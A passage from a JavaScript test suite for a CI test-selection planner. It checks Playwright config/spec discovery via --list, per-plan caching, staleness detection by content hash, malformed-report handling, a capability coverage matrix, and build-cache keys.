  const listError = planSelection(REPO, [route], {
    listChecker: () => ({ status: 1, stdout: "", stderr: "config boom" }),
  });
  assertNoFocalLeak(listError);
  assert.match(listError.reason, /cannot determine coverage for playwright\.task442\.config\.ts :: task442-wasm-availability\.spec\.ts: --list exit 1: config boom/);
  const zero = planSelection(REPO, [route], {
    listChecker: () => ({ status: 0, stdout: listJson([]), stderr: "" }),
  });
  assertNoFocalLeak(zero);
  assert.match(zero.reason, /Playwright discovers zero tests for the declared pair/);
  const errored = planSelection(REPO, ["frontend/tests/task459-logic-capability.spec.ts"], {
    listChecker: () => ({ status: 0, stdout: JSON.stringify({ suites: [], errors: [{ message: "loader boom" }] }), stderr: "" }),
  });
  assertNoFocalLeak(errored);
  assert.match(errored.reason, /playwright errors: loader boom/);
});

test("TASK-487 missing bridge witness files escalate to full without leaks", (t) => {
  const root = makeFixture(t);
  const plan = planSelection(root, ["frontend/src/engine-bridge.ts"], { listChecker: okLister487 });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /bridge witness \(playwright\.task442\.config\.ts :: task442-wasm-availability\.spec\.ts\) required by frontend\/src\/engine-bridge\.ts but missing on disk/);
});

test("TASK-487 real --list discovers each new pair with non-null cases", (t) => {
  if (!existsSync(join(REPO, "frontend/node_modules/.bin/playwright"))) {
    t.skip("playwright not installed (frontend/node_modules missing)");
    return;
  }
  for (const witness of Object.values(WITNESS_PAIRS_487)) {
    const config = Object.keys(WITNESS_PAIRS_487).find((c) => WITNESS_PAIRS_487[c] === witness);
    assert.equal(focalPairProblem(REPO, config, witness[1]), null, `${config} :: ${witness[1]} discovers >=1 case`);
  }
});

// TASK-501 (R11-L): every focal pair verified against real discovery;
// declaration, discovery and execution kept separate. Regression for
// the R11-CI-02 probe: a non-witness pair (task484) emitted a focal
// plan claiming the config "really contains" the spec while never
// invoking the lister, even when discovery would find zero tests.
function makeFocalFixture(t, files) {
  const root = mkdtempSync(join(tmpdir(), "focal501-test-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  for (const [rel, content] of Object.entries(files)) {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  }
  return root;
}
const config501 = (body) => `export default defineConfig({\n${body}\n});\n`;

test("TASK-501 zero-discovery focal pair escalates; exactly one --list per config", () => {
  const calls = [];
  const zero = (config) => {
    calls.push(config);
    return { status: 0, stdout: listJson([]), stderr: "" };
  };
  const spec = "frontend/tests/task484-undo-redo-real.spec.ts";
  const plan = planSelection(REPO, [spec], { listChecker: zero });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /playwright\.task484\.config\.ts :: task484-undo-redo-real\.spec\.ts: Playwright discovers zero tests/);
  assert.deepEqual(plan.focal.discovered, [], "full plan claims no discovered pair");
  assert.deepEqual(calls, ["playwright.task484.config.ts"], "lister invoked once for the config");
  // Spec+config triggers in one plan still list the config once
  // (TASK-513: the cache lives per plan, so a fresh lister per plan
  // is no longer needed to avoid cross-plan inheritance).
  const calls2 = [];
  const zero2 = (config) => {
    calls2.push(config);
    return { status: 0, stdout: listJson([]), stderr: "" };
  };
  const combined = planSelection(REPO, [spec, "frontend/playwright.task484.config.ts"], { listChecker: zero2 });
  assertNoFocalLeak(combined);
  assert.deepEqual(calls2, ["playwright.task484.config.ts"], "one --list per config per invocation (cached)");
});

test("TASK-501 verified focal pair records declared vs discovered, never execution", () => {
  let calls = 0;
  const ok484 = () => {
    calls++;
    return { status: 0, stdout: listJson([["task484", "task484-undo-redo-real.spec.ts"]]), stderr: "" };
  };
  const plan = planSelection(REPO, ["frontend/tests/task484-undo-redo-real.spec.ts"], { listChecker: ok484 });
  assert.equal(calls, 1, "one --list for the config");
  // Spec+config triggers together in one plan still list once.
  const both = planSelection(
    REPO,
    ["frontend/tests/task484-undo-redo-real.spec.ts", "frontend/playwright.task484.config.ts"],
    { listChecker: ok484 },
  );
  assert.equal(both.mode, "focal");
  // TASK-513 (R12-J): the second plan re-lists — the cache is per
  // plan, never process-global, so a changed listing between plans
  // cannot inherit the first plan's coverage.
  assert.equal(calls, 2, "per-plan cache: second plan verifies fresh, no inherited discovery");
  assert.equal(plan.mode, "focal");
  assert.deepEqual(plan.focal.declared, [{ config: "playwright.task484.config.ts", spec: "task484-undo-redo-real.spec.ts", via: "stem" }]);
  assert.deepEqual(plan.focal.discovered, [
    {
      config: "playwright.task484.config.ts",
      spec: "task484-undo-redo-real.spec.ts",
      tests: 1,
      identity: focalPairIdentity(REPO, "playwright.task484.config.ts", "task484-undo-redo-real.spec.ts"),
    },
  ]);
  assert.deepEqual(plan.focal.unverified, []);
  const lane = plan.steps.find((s) => s.command.includes("playwright.task484.config.ts"));
  assert.ok(lane, "verified lane emitted");
  assert.match(lane.reason, /declared \(stem\), discovered >=1 case each via --list/);
  assert.match(lane.reason, /NOT execution/);
  assert.ok(!plan.steps.some((s) => /really contains/.test(s.reason)), "no unverified containment claim");
});

test("TASK-501 spec with no declaring config is named unverified, never counted covered", () => {
  let calls = 0;
  const counting = () => {
    calls++;
    return { status: 0, stdout: listJson([["chromium", "rig-studio.spec.ts"]]), stderr: "" };
  };
  const plan = planSelection(REPO, ["frontend/tests/rig-studio.spec.ts"], { listChecker: counting });
  assert.equal(plan.mode, "focal");
  assert.equal(calls, 0, "no pair to verify: no --list subprocess for the generic lane");
  assert.deepEqual(plan.focal.discovered, []);
  assert.equal(plan.focal.unverified.length, 1);
  assert.match(plan.focal.unverified[0].reason, /coverage NOT claimed/);
  const lane = plan.steps.find((s) => s.command.includes("playwright test tests/rig-studio.spec.ts"));
  assert.match(lane.reason, /UNVERIFIED/);
});

test("TASK-501 name/config mismatch escalates instead of trusting the stem", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task999.config.ts": config501(
      '  projects: [{ name: "task999", testMatch: ["someone-else.spec.ts"] }],',
    ),
    "frontend/tests/task999-thing.spec.ts": "test('x', () => {});\n",
    "frontend/tests/someone-else.spec.ts": "test('y', () => {});\n",
  });
  const resolved = resolveFocalConfig(root, "frontend/tests/task999-thing.spec.ts");
  assert.ok(resolved?.mismatch, `stem alone must not resolve: ${JSON.stringify(resolved)}`);
  assert.match(resolved.mismatch.join(" "), /testMatch does not declare/);
  const plan = planSelection(root, ["frontend/tests/task999-thing.spec.ts"], {
    listChecker: () => ({ status: 0, stdout: listJson([["task999", "task999-thing.spec.ts"]]), stderr: "" }),
  });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /name\/config mismatch/);
});

test("TASK-501 testIgnored spec is not declared (resolver and declarations)", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task998.config.ts": config501(
      '  projects: [{ name: "task998", testIgnore: ["task998-thing.spec.ts"] }],',
    ),
    "frontend/tests/task998-thing.spec.ts": "test('x', () => {});\n",
    "frontend/tests/other.spec.ts": "test('y', () => {});\n",
  });
  const resolved = resolveFocalConfig(root, "frontend/tests/task998-thing.spec.ts");
  assert.ok(resolved?.mismatch, `ignored spec must not resolve via stem: ${JSON.stringify(resolved)}`);
  assert.deepEqual(specsForConfig(root, "playwright.task998.config.ts"), []);
  const decls = projectDeclarations(root, "playwright.task998.config.ts");
  assert.ok(!decls[0].files.includes("task998-thing.spec.ts"), "ignored file excluded from declaration");
});

test("TASK-501 grep without the spec tag does not declare the pair", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task997.config.ts": config501(
      '  projects: [{ name: "task997", grep: /@domain/ }],',
    ),
    "frontend/tests/task997-thing.spec.ts": "test('untagged', () => {});\n",
  });
  const resolved = resolveFocalConfig(root, "frontend/tests/task997-thing.spec.ts");
  assert.ok(resolved?.mismatch, `grep-filtered spec must not resolve: ${JSON.stringify(resolved)}`);
  assert.match(resolved.mismatch.join(" "), /greps @domain/);
  const plan = planSelection(root, ["frontend/tests/task997-thing.spec.ts"], {
    listChecker: () => ({ status: 0, stdout: listJson([["task997", "task997-thing.spec.ts"]]), stderr: "" }),
  });
  assertNoFocalLeak(plan);
});

test("TASK-501 quoted tag in a comment is not a tag; explicit-file step must intersect testMatch", (t) => {
  assert.equal(specTags('// "@domain" in a header comment\ntest("x", () => {});\n').has("domain"), false);
  assert.equal(specTags('/* @domain */\ntest("x @domain", () => {});\n').has("domain"), true, "real title tag survives comment stripping");
  const root = makeFocalFixture(t, {
    "frontend/playwright.domain.config.ts": config501(
      '  projects: [{ name: "chromium", testMatch: ["wired.spec.ts"] }],',
    ),
    "frontend/tests/wired.spec.ts": "test('wired', () => {});\n",
    "frontend/tests/contra.spec.ts": "test('contra', () => {});\n",
    "pipelines/ci/full.pipeline.kts":
      'sh("npx playwright test --config=playwright.domain.config.ts tests/contra.spec.ts tests/wired.spec.ts")\n',
    "pipelines/ci/quick.pipeline.kts": 'sh("true")\n',
    "pipelines/gates/contracts.pipeline.kts": 'sh("true")\n',
    "pipelines/maintenance/performance.pipeline.kts": 'sh("true")\n',
  });
  const cov = specCoverage(root);
  assert.equal(cov.coveredBy.has("wired.spec.ts"), true, "explicit file intersecting testMatch is declared covered");
  assert.equal(cov.coveredBy.has("contra.spec.ts"), false, "explicit file contradicting testMatch is an orphan, not covered");
});

test("TASK-501 discovery contrast reports declared beside discovered pairs", (t) => {
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  const { results } = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: listJson([["chromium", "task443-boot-menus.spec.ts"]]),
    stderr: "",
  }));
  assert.equal(results[0].declaredPairs, 1);
  assert.equal(results[0].discoveredPairs, 1);
  assert.equal(results[0].state, "discovered", "discovered state never claims execution");
});

test("TASK-501 real --list discovers each sampled focal pair (non-null sample)", (t) => {
  if (!existsSync(join(REPO, "frontend/node_modules/.bin/playwright"))) {
    t.skip("playwright not installed (frontend/node_modules missing)");
    return;
  }
  const sample = [
    ["playwright.task484.config.ts", "task484-undo-redo-real.spec.ts"],
    ["playwright.task469.config.ts", "task469-save-failure-keeps-draft.spec.ts"],
    ["playwright.task483.config.ts", "task483-logic-read-health.spec.ts"],
    ["playwright.task447.config.ts", "task447-course-add-component.spec.ts"],
    ["playwright.smoke.config.ts", "capabilities-smoke.spec.ts"],
  ];
  for (const [config, spec] of sample) {
    const start = performance.now();
    assert.equal(focalPairProblem(REPO, config, spec), null, `${config} :: ${spec} discovers >=1 case for real`);
    t.diagnostic(`${config} :: ${spec} real --list ${(performance.now() - start).toFixed(0)} ms`);
  }
  // TASK-513 / TASK-501 AC4: a repeat standalone check re-lists
  // fresh (no cross-call cache to inherit), at the same order of
  // cost as the first call — there is no stale "warm" shortcut.
  const [config, spec] = sample[0];
  const start = performance.now();
  assert.equal(focalPairProblem(REPO, config, spec), null, `${config} :: ${spec} re-verifies fresh on repeat`);
  t.diagnostic(`${config} :: ${spec} repeat real --list (fresh, TASK-513) ${(performance.now() - start).toFixed(0)} ms`);
});

// TASK-513 (R12-J): identity and freshness of focal discovery.
// Regression for the R12-CI-A probe: a module-scope --list cache let
// a second plan inherit the first plan's coverage after the listing
// changed, and basename identity let a root homonym credit (and
// command) a nested spec; R12-CI-C: a foreign JSON log object read
// as a valid empty report.
test("TASK-513 second plan re-lists: changed listing never inherits first plan coverage", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task999.config.ts": config501('  projects: [{ name: "task999" }],'),
    "frontend/tests/task999-thing.spec.ts": "test('x', () => {});\n",
  });
  const spec = "frontend/tests/task999-thing.spec.ts";
  let calls = 0;
  let report = listJson([["task999", "task999-thing.spec.ts"]]);
  const checker = () => {
    calls++;
    return { status: 0, stdout: report, stderr: "" };
  };
  const first = planSelection(root, [spec], { listChecker: checker });
  assert.equal(first.mode, "focal");
  assert.equal(first.focal.discovered[0].spec, "task999-thing.spec.ts");
  report = listJson([]); // listing changes under the same checker/process
  const second = planSelection(root, [spec], { listChecker: checker });
  assertNoFocalLeak(second);
  assert.match(second.reason, /Playwright discovers zero tests for the declared pair/);
  assert.equal(calls, 2, "one fresh --list per plan; no inherited coverage");
  // Within ONE plan, spec+config triggers still share a single --list.
  report = listJson([["task999", "task999-thing.spec.ts"]]);
  const combined = planSelection(root, [spec, "frontend/playwright.task999.config.ts"], { listChecker: checker });
  assert.equal(combined.mode, "focal");
  assert.equal(calls, 3, "exactly one additional --list for the combined plan");
});

test("TASK-513 spec or config changed during its --list is stale discovery, claims nothing", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task999.config.ts": config501('  projects: [{ name: "task999" }],'),
    "frontend/tests/task999-thing.spec.ts": "test('before list', () => {});\n",
  });
  const mutatingChecker = () => {
    // The file changes between the identity snapshot and the listing
    // result being credited (edit landing mid-verification).
    writeFileSync(join(root, "frontend/tests/task999-thing.spec.ts"), "test('edited during list', () => {});\n");
    return { status: 0, stdout: listJson([["task999", "task999-thing.spec.ts"]]), stderr: "" };
  };
  const plan = planSelection(root, ["frontend/tests/task999-thing.spec.ts"], { listChecker: mutatingChecker });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /stale discovery for playwright\.task999\.config\.ts :: task999-thing\.spec\.ts/);
  assert.match(plan.reason, /changed during --list/);
  assert.deepEqual(plan.focal.discovered, [], "stale discovery is never recorded as discovered");
});

test("TASK-513 homonymous specs in different directories are never confused", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task999.config.ts": config501('  projects: [{ name: "task999", testMatch: ["**/task999-thing.spec.ts"] }],'),
    "frontend/tests/task999-thing.spec.ts": "test('root', () => {});\n",
    "frontend/tests/nested/task999-thing.spec.ts": "test('nested', () => {});\n",
  });
  assert.deepEqual(specsForConfig(root, "playwright.task999.config.ts"), ["nested/task999-thing.spec.ts", "task999-thing.spec.ts"]);
  const reporting = (file) => () => ({ status: 0, stdout: listJson([["task999", file]]), stderr: "" });
  // Changed nested spec, listing proves only the root homonym: zero for the declared pair.
  const wrongNested = planSelection(root, ["frontend/tests/nested/task999-thing.spec.ts"], { listChecker: reporting("task999-thing.spec.ts") });
  assertNoFocalLeak(wrongNested);
  assert.match(wrongNested.reason, /playwright\.task999\.config\.ts :: nested\/task999-thing\.spec\.ts: Playwright discovers zero tests/);
  // Listing proves the exact nested file: focal lane runs THAT file.
  const nested = planSelection(root, ["frontend/tests/nested/task999-thing.spec.ts"], { listChecker: reporting("nested/task999-thing.spec.ts") });
  assert.equal(nested.mode, "focal");
  assert.equal(nested.focal.discovered[0].spec, "nested/task999-thing.spec.ts");
  assert.equal(nested.focal.discovered[0].identity.spec, "frontend/tests/nested/task999-thing.spec.ts");
  assert.ok(nested.steps.some((s) => s.command.includes("--config=playwright.task999.config.ts tests/nested/task999-thing.spec.ts")), "lane names the nested file, not the root homonym");
  // And symmetrically: changed root spec is not credited by a nested-only listing.
  const wrongRoot = planSelection(root, ["frontend/tests/task999-thing.spec.ts"], { listChecker: reporting("nested/task999-thing.spec.ts") });
  assertNoFocalLeak(wrongRoot);
  assert.match(wrongRoot.reason, /playwright\.task999\.config\.ts :: task999-thing\.spec\.ts: Playwright discovers zero tests/);
});

test("TASK-513 recorded identity goes stale on edit, rename-away, tampering or missing stamp", (t) => {
  const nestedPath = "frontend/tests/nested/task999-thing.spec.ts";
  const root = makeFocalFixture(t, {
    "frontend/playwright.task999.config.ts": config501('  projects: [{ name: "task999", testMatch: ["**/task999-thing.spec.ts"] }],'),
    "frontend/tests/task999-thing.spec.ts": "test('root', () => {});\n",
    [nestedPath]: "test('nested v1', () => {});\n",
  });
  const plan = planSelection(root, [nestedPath], {
    listChecker: () => ({ status: 0, stdout: listJson([["task999", "nested/task999-thing.spec.ts"]]), stderr: "" }),
  });
  assert.equal(plan.mode, "focal");
  const entry = plan.focal.discovered[0];
  assert.equal(focalDiscoveryFreshness(root, entry).fresh, true, "fresh right after discovery");
  const tampered = { ...entry, identity: { ...entry.identity, specSha256: "f".repeat(64) } };
  assert.equal(focalDiscoveryFreshness(root, tampered).fresh, false, "tampered (corrupt-cache) stamp is stale");
  const stampless = { config: entry.config, spec: entry.spec, tests: entry.tests };
  const noStamp = focalDiscoveryFreshness(root, stampless);
  assert.equal(noStamp.fresh, false);
  assert.match(noStamp.problems.join(" "), /no complete identity stamp/);
  writeFileSync(join(root, nestedPath), "test('nested v2 edited', () => {});\n");
  const edited = focalDiscoveryFreshness(root, entry);
  assert.equal(edited.fresh, false);
  assert.match(edited.problems.join(" "), /content changed since discovery/);
  writeFileSync(join(root, nestedPath), "test('nested v1', () => {});\n");
  assert.equal(focalDiscoveryFreshness(root, entry).fresh, true, "restoring the stamped content is fresh again");
  rmSync(join(root, nestedPath)); // renamed away: only the root homonym remains
  const renamed = focalDiscoveryFreshness(root, entry);
  assert.equal(renamed.fresh, false, "a same-named root file does not keep the nested discovery fresh");
  assert.match(renamed.problems.join(" "), /missing or unreadable on disk since discovery/);
});

test("TASK-513 foreign or malformed --list report is list-error, not a valid empty listing", (t) => {
  assert.throws(() => parseListJson('{"message":"collection log only"}'), /invalid Playwright --list report schema: suites must be an array/);
  assert.throws(() => parseListJson('{"suites":[]}'), /errors must be an array/);
  assert.throws(() => parseListJson('{"errors":[]}'), /suites must be an array/);
  assert.throws(() => parseListJson("[]"), /expected a JSON object report/);
  const empty = parseListJson('{"suites":[],"errors":[]}');
  assert.equal(empty.pairs.size, 0, "a genuinely empty real report still parses to zero pairs");
  assert.deepEqual(empty.errors, []);
  // A foreign log block ahead of the real report does not stop the scan.
  const noisyForeign = '{"message":"collection log only"}\n' + listJson([["x", "a.spec.ts"]]);
  assert.equal(parseListJson(noisyForeign).pairs.get("x::a.spec.ts"), 1);
  // Contrast classifies foreign output list-error (never discovered/mismatch).
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  const { results, ok } = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: '{"message":"collection log only"}',
    stderr: "",
  }));
  assert.equal(ok, false);
  assert.equal(results[0].state, "list-error");
  assert.match(results[0].detail, /invalid Playwright --list report schema/);
  // Focal verification escalates on the same foreign report.
  const problem = focalPairProblem(REPO, "playwright.task484.config.ts", "task484-undo-redo-real.spec.ts", () => ({
    status: 0,
    stdout: '{"message":"collection log only"}',
    stderr: "",
  }));
  assert.match(problem, /unparseable --list JSON: invalid Playwright --list report schema: suites must be an array/);
});

// ── TASK-563: capability coverage map (derived matrix + nominal
// witnesses + impact ranking). Pure-core fixtures; no subprocess.
test("TASK-563 matrix cells derive from surfaces/ui_only_surfaces/status", () => {
  const base = { status: "available", surfaces: ["gui", "cli", "sdk", "mcp", "code-mode"], ui_only_surfaces: ["gui"] };
  assert.equal(deriveCell(base, "gui"), "ui-only");
  assert.equal(deriveCell(base, "cli"), "available");
  assert.equal(deriveCell(base, "web-mcp"), "not-exposed");
  const excPassport = { exception: "MCP/CodeMode not applicable: bounded responses" };
  assert.equal(deriveCell(base, "mcp", excPassport), "available", "declared surface stays available despite exception text elsewhere");
  const noMcp = { status: "available", surfaces: ["cli", "sdk"], ui_only_surfaces: [] };
  assert.equal(deriveCell(noMcp, "mcp", excPassport), "not-applicable");
  assert.equal(deriveCell(noMcp, "gui", excPassport), "not-exposed");
  const ui = { status: "ui-only", surfaces: ["gui"], ui_only_surfaces: [] };
  assert.equal(deriveCell(ui, "gui"), "ui-only");
  assert.equal(deriveCell(ui, "cli"), "not-exposed");
});

test("TASK-563 verdicts separate nominal witness, passport-only and no evidence; broken refs are operation-shaped only", () => {
  const capabilities = [
    { id: "alpha.witnessed", api: "editor-cli", operation: "alpha.witnessed", status: "available", effect: "external-write", surfaces: ["gui", "cli", "sdk", "mcp", "code-mode"], ui_only_surfaces: [] },
    { id: "alpha.passport_only", api: "editor-cli", operation: "alpha.passport_only", status: "available", effect: "external-write", surfaces: ["gui", "cli", "sdk", "mcp", "code-mode"], ui_only_surfaces: [] },
    { id: "beta.frontend", api: "frontend-workspace", operation: "beta.frontend", status: "ui-only", effect: "write", surfaces: ["gui"], ui_only_surfaces: [] },
  ];
  const passportsById = new Map([
    ["alpha.witnessed", { verified: true }],
    ["alpha.passport_only", { verified: true }],
    ["beta.frontend", { verified: false }],
  ]);
  const corpus = {
    rust: new Map([["crates/editor-application/tests/producer.rs", 'call("alpha.witnessed"); call("alpha.delete"); call("alpha-some-file.rs"); const t = "alpha.passport_only_token";']]),
    specs: new Map(),
    nodeProofs: new Map(),
  };
  const { rows, brokenNative, counts } = analyzeCoverage({ capabilities, passportsById, corpus });
  const byId = Object.fromEntries(rows.map((r) => [r.id, r]));
  assert.equal(byId["alpha.witnessed"].verdict, "con-testigo");
  assert.equal(byId["alpha.passport_only"].verdict, "declarado-sin-testigo");
  assert.equal(byId["beta.frontend"].verdict, "sin-evidencia");
  assert.deepEqual(counts, { "con-testigo": 1, "declarado-sin-testigo": 1, "sin-evidencia": 1 });
  // alpha.delete: catalog family + generic-verb suffix, no such id -> flagged.
  // alpha-some-file.rs: file name, family prefix not in catalog -> not flagged.
  assert.deepEqual(brokenNative.map((b) => b.ref), ["alpha.delete"]);
  // alpha.witnessed has a native witness but no GUI spec witness:
  // evidence elsewhere, gap on this surface (never conflated).
  assert.ok(byId["alpha.witnessed"].gapSurfaces.includes("gui"));
  assert.equal(byId["alpha.witnessed"].partialSurface, true);
});

test("TASK-563 ranking is by impact, not alphabetical; new capability and removed witness change the selection", () => {
  const mk = (id, effect, surfaces, api = "editor-cli") => ({ id, api, operation: id, status: "available", effect, surfaces, ui_only_surfaces: [] });
  const caps = [
    mk("aaa.read_tiny", "read", ["cli"]),
    mk("zeta.big_write", "external-write", ["gui", "cli", "sdk", "mcp", "code-mode"]),
  ];
  const corpus = { rust: new Map([["crates/editor-application/tests/p.rs", 'call("zeta.big_write")']]), specs: new Map(), nodeProofs: new Map() };
  const passports = (list) => new Map(list.map((c) => [c.id, { verified: true }]));
  let out = analyzeCoverage({ capabilities: caps, passportsById: passports(caps), corpus });
  assert.equal(out.rows.find((r) => r.id === "zeta.big_write").verdict, "con-testigo");
  assert.equal(out.ranking[0].id, "aaa.read_tiny", "only gap so far");
  // A newly declared capability with no witness enters the ranking.
  const caps2 = [...caps, mk("mmm.new_write", "external-write", ["gui", "cli", "sdk", "mcp", "code-mode"])];
  out = analyzeCoverage({ capabilities: caps2, passportsById: passports(caps2), corpus });
  assert.equal(out.ranking[0].id, "mmm.new_write", "new external-write capability outranks the read-only gap");
  assert.notEqual(out.ranking[0].id, "aaa.read_tiny");
  // Removing the witness text drops zeta.big_write back into the gaps.
  const corpus2 = { rust: new Map([["crates/editor-application/tests/p.rs", "// witness removed"]]), specs: new Map(), nodeProofs: new Map() };
  out = analyzeCoverage({ capabilities: caps2, passportsById: passports(caps2), corpus: corpus2 });
  assert.ok(out.ranking.some((r) => r.id === "zeta.big_write"), "retired witness reopens the gap");
  assert.ok(out.ranking.findIndex((r) => r.id === "zeta.big_write") < out.ranking.findIndex((r) => r.id === "aaa.read_tiny"));
});

test("TASK-563 real catalog: verdicts partition the golden and matrix semantics hold", () => {
  const catalog = loadCatalog(REPO);
  assert.ok(catalog.capabilities.length > 0);
  const byId = Object.fromEntries(catalog.capabilities.map((c) => [c.id, c]));
  assert.equal(deriveCell(byId["scene.create"], "gui"), "ui-only");
  assert.equal(deriveCell(byId["scene.create"], "web-mcp", catalog.passportsById.get("scene.create")), "not-exposed");
  assert.equal(deriveCell(byId["scene.open"], "mcp", catalog.passportsById.get("scene.open")), "not-applicable");
  assert.equal(deriveCell(byId["scene.create"], "cli"), "available");
  assert.equal(deriveCell(byId["edit.undo"], "web-mcp"), "available");
  const corpus = { rust: new Map(), specs: new Map(), nodeProofs: new Map() };
  const { rows, counts } = analyzeCoverage({ capabilities: catalog.capabilities, passportsById: catalog.passportsById, corpus });
  const total = Object.values(counts).reduce((s, n) => s + n, 0);
  assert.equal(total, catalog.capabilities.length, "every declared capability classified exactly once");
  assert.equal(rows.length, catalog.capabilities.length);
});

test("TASK-585 build-cache catalog drift: cases unique and selection keeps inventory check", () => {
  assert.ok(BUILD_CACHE_CASES.length > 0);
  assert.equal(new Set(BUILD_CACHE_CASES).size, BUILD_CACHE_CASES.length, "case ids unique");
  const plan = planSelection(REPO, ["tools/pipeline-inventory/build-cache-probe.mjs"]);
  assert.ok(plan.steps.some((s) => s.command.includes("tools/pipeline-inventory/inventory.mjs")), "probe path keeps inventory step");
});

test("TASK-585 cache key: stable per identity, sensitive to profile/target/template/fingerprint", () => {
  const base = { planFingerprint: "f".repeat(64), templateSha256: "t".repeat(64), profile: "desktop", target: "linux" };
  const key = cacheKeyFor(base);
  assert.equal(cacheKeyFor({ ...base }), key);
  for (const patch of [{ profile: "web" }, { target: "wasm" }, { templateSha256: "u".repeat(64) }, { planFingerprint: "e".repeat(64) }]) {
    assert.notEqual(cacheKeyFor({ ...base, ...patch }), key, JSON.stringify(patch));
  }
});

// TASK-609 (L17-12): grouped enumeration in one process. One
// --list invocation per (config, fingerprint) serves every project
// query; a changed spec, collection-time dependency, lockfile,
// manifest or config invalidates the cached listing.
test("TASK-609 grouped cache: one invocation per config, fingerprint change re-lists", (t) => {
  const root = makeFocalFixture(t, {
    "frontend/playwright.task609.config.ts": config501('  projects: [{ name: "alpha" }, { name: "beta" }],'),
    "frontend/playwright.other.config.ts": config501('  projects: [{ name: "alpha" }],'),
    "frontend/tests/task609-thing.spec.ts": "test('one', () => {});\n",
    "frontend/package.json": "{}\n",
    "frontend/package-lock.json": "{}\n",
    "frontend/src/services/sampleLoader.ts": "export const x = 1;\n",
  });
  let calls = 0;
  const fake = () => {
    calls++;
    return { status: 0, stdout: listJson([["alpha", "task609-thing.spec.ts"]]), stderr: "" };
  };
  const cache = createEnumerationCache();
  const lister = createCachedLister(root, fake, cache);
  const first = lister("playwright.task609.config.ts");
  const again = lister("frontend/playwright.task609.config.ts");
  assert.equal(again, first, "second project query against the same config is the grouped listing");
  assert.equal(calls, 1, "same config listed once per fingerprint");
  lister("playwright.other.config.ts");
  assert.equal(calls, 2, "a different config is its own invocation");
  const edit = (rel, content) => writeFileSync(join(root, rel), content);
  edit("frontend/tests/task609-thing.spec.ts", "test('two', () => {});\n");
  lister("playwright.task609.config.ts");
  assert.equal(calls, 3, "spec change invalidates");
  edit("frontend/package-lock.json", "{\"lockfileVersion\":3}\n");
  lister("playwright.task609.config.ts");
  assert.equal(calls, 4, "lockfile change invalidates");
  edit("frontend/package.json", "{\"dependencies\":{}}\n");
  lister("playwright.task609.config.ts");
  assert.equal(calls, 5, "dependency manifest change invalidates");
  edit("frontend/src/services/sampleLoader.ts", "export const x = 2;\n");
  lister("playwright.task609.config.ts");
  assert.equal(calls, 6, "collection-time dependency change invalidates");
  edit("frontend/playwright.task609.config.ts", config501('  projects: [{ name: "gamma" }],'));
  lister("playwright.task609.config.ts");
  assert.equal(calls, 7, "config change invalidates");
  assert.deepEqual(enumerationStats(cache), { invocations: 7, hits: 1, entries: 2 });
});

// TASK-609: enumeration failure is reported as such, with its cause
// separated — a Node 24 JSON import failure is never a missing
// Cargo toolchain and vice versa, and no declared test is silently
// omitted (the pair counts stay on the result).
test("TASK-609 list-error causes are separated: json-import vs cargo-missing vs playwright-missing", (t) => {
  assert.equal(
    listErrorCause('TypeError: Module "file:///x/frontend/bundle-inventory.json" needs an import attribute of "type: json"'),
    "json-import",
  );
  assert.equal(listErrorCause("ERR_IMPORT_ATTRIBUTE_MISSING"), "json-import");
  assert.equal(listErrorCause("spawnSync cargo ENOENT"), "cargo-missing");
  assert.equal(listErrorCause("playwright binary missing: /x/playwright"), "playwright-missing");
  assert.equal(listErrorCause("config boom"), "list-failure");

  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  const exitJson = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 1,
    stdout: 'needs an import attribute of "type: json" (bundle-inventory.json)',
    stderr: "",
  }));
  assert.equal(exitJson.results[0].state, "list-error");
  assert.equal(exitJson.results[0].cause, "json-import");
  assert.match(exitJson.results[0].detail, /cause=json-import/);
  assert.equal(exitJson.results[0].declaredPairs, 1, "declared pairs stay visible on failure");
  assert.equal(exitJson.invocations, 1, "invocation count reported for comparison with the old route");

  const erroredJson = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: JSON.stringify({
      suites: [],
      errors: [{ message: 'Module "bundle-inventory.json" needs an import attribute of "type: json"' }],
    }),
    stderr: "",
  }));
  assert.equal(erroredJson.results[0].state, "list-error");
  assert.equal(erroredJson.results[0].cause, "json-import");
});

// TASK-607 (L17-10): change-kind lanes — texto (diálogo), física sin
// pantalla (ocho diferenciales + controles históricos) y entrega
// (exportación limpia). Synthetic metadata proves the model without
// the real Cargo graph; declaration is metadata membership, and any
// gap or unknown physics/text surface widens to full (AC3).
function meta607(overrides = {}) {
  const base = {
    "editor-model": ["localization", "rig_parity"],
    "editor-application": ["differential_contract", "changeset_undo_redo", "game_build", "game_plan", "gallery_corpus", "rig_parity", "scene_cli"],
    "editor-bevy": [
      "actuator_parity", "gameplay_lab_parity", "hot_reload_play_mode_parity", "kernel_legacy_parity",
      "keyboard_input_state_parity", "preview_inspector_parity", "replay_preview_differential",
      "runtime_buses_parity", "rig_runtime", "task507_history_authority",
    ],
    "gameplay-runtime": [],
    "editor-semantic-cohort": ["localization_service"],
  };
  return fakeMetadata(
    Object.entries({ ...base, ...overrides }).map(([name, testTargets]) => ({ name, testTargets })),
  );
}

const EIGHT_DIFFERENTIALS_607 = [
  "actuator_parity", "gameplay_lab_parity", "hot_reload_play_mode_parity", "kernel_legacy_parity",
  "keyboard_input_state_parity", "preview_inspector_parity", "replay_preview_differential", "runtime_buses_parity",
];

